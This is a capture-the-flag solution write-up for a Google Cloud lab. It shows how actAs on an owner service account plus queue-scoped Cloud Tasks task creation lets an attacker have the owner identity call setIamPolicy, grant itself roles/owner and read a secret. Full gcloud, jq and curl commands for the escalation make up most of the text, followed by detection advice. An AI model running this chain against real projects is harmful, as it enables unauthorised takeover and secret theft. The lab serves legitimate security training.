# Solution: Cloud Tasks Task Create on Existing Queue with actAs to Admin (IAM Mutation)

Cloud Tasks is a managed queue for dispatching HTTP work asynchronously. Like Cloud Scheduler, a task can be told to authenticate its outbound HTTP call as an arbitrary service account by naming that account in `httpRequest.oauthToken.serviceAccountEmail`. GCP enforces `iam.serviceAccounts.actAs` on that named account at task-creation time — the direct analog of AWS `iam:PassRole`. If you can both act as a privileged service account and enqueue a task that runs as it, you control what that privileged identity does over HTTP.

This lab is the lower-privilege variant of `gcp-cloudtasks-001`. There, the attacker had to create their own queue (`cloudtasks.queues.create`). Here the queue already exists and the only Cloud Tasks permission you hold is `cloudtasks.tasks.create` — and crucially it is granted at the **queue resource level**, not project-wide. An attacker whose sole Cloud Tasks capability is a binding on one specific queue can still pull off the full escalation. That matters for defenders: a posture scan that only reads project-level IAM will declare this project clean, because the dangerous grant lives on the queue resource itself.

The twist is that Cloud Tasks (like Cloud Scheduler) restricts task target URIs to `googleapis.com` domains and discards the target's HTTP response. You never see the target service account's token, and you cannot exfiltrate anything to an attacker endpoint. So the win is not token theft — it is an **IAM mutation**. You point the task at `cloudresourcemanager.googleapis.com/...:setIamPolicy` and have the privileged identity grant *you* `roles/owner`. Then you read the flag with your own, now-elevated, credentials.

## The Challenge

You control `pl-prod-ct002-start`, a service account whose only project-level role is a recon-only helpful custom role (no privilege-bearing project-level grant). Two custom-role grants make it dangerous:

- `iam.serviceAccounts.actAs` on `pl-prod-ct002-target` (SA-scoped — bound on the target service account, not the project)
- `cloudtasks.tasks.create` on the queue `pl-prod-ct002-queue` (queue-scoped — bound on the queue resource, not the project)

`pl-prod-ct002-target` holds `roles/owner` on the project. Your goal is to reach the CTF flag stored in Secret Manager (`pl-gcp-cloudtasks-002-flag`), which `pl-prod-ct002-start` cannot read today.

## Reconnaissance

First, confirm who you are and that you genuinely lack privilege. Terraform granted your deployer ADC identity `serviceAccountTokenCreator` on the starting SA, so you impersonate it rather than using a static key:

```bash
gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com

# This should fail — starting_sa has no project role yet
gcloud secrets versions access latest --secret=pl-gcp-cloudtasks-002-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

Now find your leverage. Enumerate service accounts and inspect their IAM policies to find one on which you hold `iam.serviceAccounts.actAs`:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com

gcloud iam service-accounts get-iam-policy \
    pl-prod-ct002-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com
```

Confirm the target is worth acting as — it holds `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner")'
```

Finally, confirm the queue you can enqueue on already exists and is running. You do not need to (and cannot) create one:

```bash
gcloud tasks queues describe pl-prod-ct002-queue --location=REGION --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com
```

## Exploitation

The plan: enqueue an HTTP task on the existing queue whose `oauthToken` names `target_sa` and whose URI calls `setIamPolicy` to add you to `roles/owner`.

Build the request body first. Read the current project policy so you preserve existing bindings, then add the starting SA to `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json > /tmp/current_policy.json

STARTING_SA_MEMBER="serviceAccount:pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com"

jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
' /tmp/current_policy.json > /tmp/modified_policy.json

# Wrap in the setIamPolicy envelope
jq -n --argjson p "$(cat /tmp/modified_policy.json)" '{"policy": $p}' > /tmp/setiam_body.json
```

Now enqueue the task on the pre-existing queue, as the starting SA. `actAs` on `target_sa` is checked right here, at task creation:

```bash
gcloud tasks create-http-task pl-ct002-attack-task \
    --queue=pl-prod-ct002-queue \
    --location=REGION \
    --url="https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy" \
    --method=POST \
    --header="Content-Type:application/json" \
    --body-content="$(cat /tmp/setiam_body.json)" \
    --oauth-service-account-email="pl-prod-ct002-target@PROJECT_ID.iam.gserviceaccount.com" \
    --oauth-token-scope="https://www.googleapis.com/auth/cloud-platform" \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com
```

**Raw API alternative** (the true technique minimum — drops `resourcemanager.projects.get`, which only `gcloud` needs for its preflight). The body is base64-encoded in the task definition:

```bash
ACCESS_TOKEN=$(gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com)
BODY_B64=$(openssl base64 -A < /tmp/setiam_body.json)

curl -X POST \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d "$(jq -n --arg b64 "$BODY_B64" '{
    task: {
      httpRequest: {
        url: "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy",
        httpMethod: "POST",
        headers: {"Content-Type": "application/json"},
        body: $b64,
        oauthToken: {
          serviceAccountEmail: "pl-prod-ct002-target@PROJECT_ID.iam.gserviceaccount.com",
          scope: "https://www.googleapis.com/auth/cloud-platform"
        }
      }
    }
  }')" \
  "https://cloudtasks.googleapis.com/v2/projects/PROJECT_ID/locations/REGION/queues/pl-prod-ct002-queue/tasks"
```

Unlike Cloud Scheduler, there is no cron schedule and no force-run step — Cloud Tasks dispatches the task immediately. When it fires, the Cloud Tasks service agent mints a token for `target_sa` and sends the `setIamPolicy` call authenticated as the owner identity.

## Verification

Wait roughly 30-60 seconds for the task to dispatch and IAM to propagate, then confirm the new binding:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should now include: "serviceAccount:pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com"
```

If the starting SA is not there yet, give the task another moment to dispatch and re-check — the IAM mutation is asynchronous.

## Capture the Flag

You are now `roles/owner`. Read the flag using the starting SA's own (newly elevated) credentials — no stolen token, just your own bearer token:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-cloudtasks-002-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct002-start@PROJECT_ID.iam.gserviceaccount.com
```

This works because `roles/owner` natively includes `secretmanager.versions.access` across every secret in the project. The escalation never required reading the target service account's token or any HTTP response from Cloud Tasks — the single `setIamPolicy` call rewrote the project's IAM policy in your favor, and from that point on your own identity carries administrative rights.

## What Happened

You turned two narrowly-scoped grants — `iam.serviceAccounts.actAs` on one service account and `cloudtasks.tasks.create` on one queue — into full project ownership. By enqueuing a single HTTP task that authenticated as a `roles/owner` service account and called `setIamPolicy`, you had that privileged identity add you to `roles/owner`, then read the flag as yourself.

The real-world lesson is twofold. First, `actAs` plus any create-with-identity primitive (Cloud Tasks, Cloud Scheduler, Cloud Run, Cloud Functions, Cloud Build) is a privilege escalation toxic combination, exactly like AWS `iam:PassRole`. Second — and specific to this variant — the Cloud Tasks permission was granted at the queue resource level, invisible to project-level IAM reviews. Least privilege at the project tier means nothing if a dangerous capability is hiding in a resource-level binding. Detection here hinges on inspecting resource-scoped IAM policies and on watching for a `CreateTask` whose `oauthToken` names a privileged account, immediately followed by a `SetIamPolicy` that adds the caller to `roles/owner`.
